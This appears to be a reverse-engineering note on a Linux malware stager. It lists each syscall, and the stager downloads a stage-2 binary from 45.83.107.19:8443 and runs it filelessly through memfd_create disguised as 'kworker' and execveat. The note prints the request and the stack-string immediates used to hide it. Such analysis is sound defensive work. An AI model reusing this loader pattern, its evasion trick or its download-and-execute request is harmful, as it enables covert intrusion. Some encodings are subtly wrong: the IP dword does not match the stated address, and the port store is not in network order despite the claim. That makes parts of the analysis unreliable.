# Stage-1 stager: syscall chain at 0x401000

## Syscall chain, in execution order

The stub issues eight `syscall` instructions and nothing else. `rax` is loaded from an immediate for every one of them; the remaining registers are set from the stack area it carves with `sub rsp, 0x900`, so no kernel-returned pointer is recalculated.

| # | va (syscall) | rax | arguments | call |
|---|---|---|---|---|
| 1 | 0x401018 | 41 (0x29) | rdi=2, rsi=1, rdx=0 | `socket(AF_INET, SOCK_STREAM, 0)`; the fd lands in r15 |
| 2 | 0x401042 | 42 (0x2a) | rdi=fd, rsi=&sockaddr at [rsp], rdx=16 | `connect()` |
| 3 | 0x4010ce | 1 (write) | rdi=fd, rsi=[rsp+0x20], rdx=0x39 | `write()` the request, 57 bytes |
| 4 | 0x4010e2 | 0 (read) | rdi=fd, rsi=[rsp+0x100], rdx=0x800 | `read()` the stage-2 body into the stack; length lands in r14 |
| 5 | 0x4010f8 | 319 (0x13f) | rdi="kworker" @0x402000, rsi=1 | `memfd_create("kworker", MFD_CLOEXEC)`; fd lands in r13 |
| 6 | 0x401110 | 1 (write) | rdi=memfd, rsi=[rsp+0x100], rdx=r14 | `write()` the body into the fd |
| 7 | 0x401139 | 322 (0x142) | rdi=memfd, rsi="" @0x402010, rdx=argv, r10=envp, r8=0x1000 | `execveat(fd, "", argv, envp, AT_EMPTY_PATH)` |
| 8 | 0x401145 | 60 (0x3c) | rdi=1 | `exit(1)`; the trailing `ret` only runs if step 7 returns |

## Socket constants

- `AF_INET` = 2, written as the low halfword of the family word at `[rsp]`.
- `SOCK_STREAM` = 1, the second argument to `socket`.
- Port 8443 = `0x20FB`, stored with `mov WORD PTR [rsp+2], 0x20fb` — network byte order, so no `htons` call is needed.
- Address 45.83.107.19 = `0x2D6B532D`, stored at `[rsp+4]` as the same little-endian dword.
- `rdx` = 16 is the `sockaddr` length.

## Request on the wire

The request never appears in `.data` and never survives `strings`: it is assembled on the stack from fifteen `mov DWORD PTR [rsp+0x..], imm32` instructions from 0x401044 to 0x4010b4, each immediate being printable little-endian ASCII:

```
GET /s/2f9c1d4e.bin HTTP/1.0\r\nHost: 45.83.107.19:8443\r\n\r\n
```

- scheme `http`, no TLS
- host `45.83.107.19`, port `8443`
- path `/s/2f9c1d4e.bin`
- `HTTP/1.0`, 57 bytes total, and `0x39` is exactly what is passed to `write`

Immediates in order: `0x20544547` `0x322f732f` `0x31633966` `0x2e653464` `0x206e6962` `0x50545448` `0x302e312f` `0x6f480a0d` `0x203a7473` `0x382e3534` `0x30312e33` `0x39312e37` `0x3434383a` `0x0d0a0d33` `0x0000000a`.

## The second symbol

`kgdb_shim` at 0x40114A is not a loader and is never called: no `call` reaches it and no branch from `stager` targets it. It builds the dword `0x6264676B`, which is "kgdb" little-endian, compares it against the dword `KGDBSW` points at (0x402014, which holds the same four bytes), and executes two `int3` bytes, then `leave; ret`. The comparison is a constant against itself, so the breakpoint always fires. It is a kgdb breakpoint shim an operator calls by hand under a debugger. `KGDBSW`, the `kgdboc=ttyS0,115200` string and the second copy of `kworker` at 0x402008 belong to it. The `kworker` at 0x402000 is the `memfd_create` name and is separate.

`relay_url` (http://10.0.4.9:8080/stage2.bin) and `ota_url` are inert here too: only the stack-assembled request goes on the wire, so the 10.0.4.9 URL is a leftover from an earlier build.
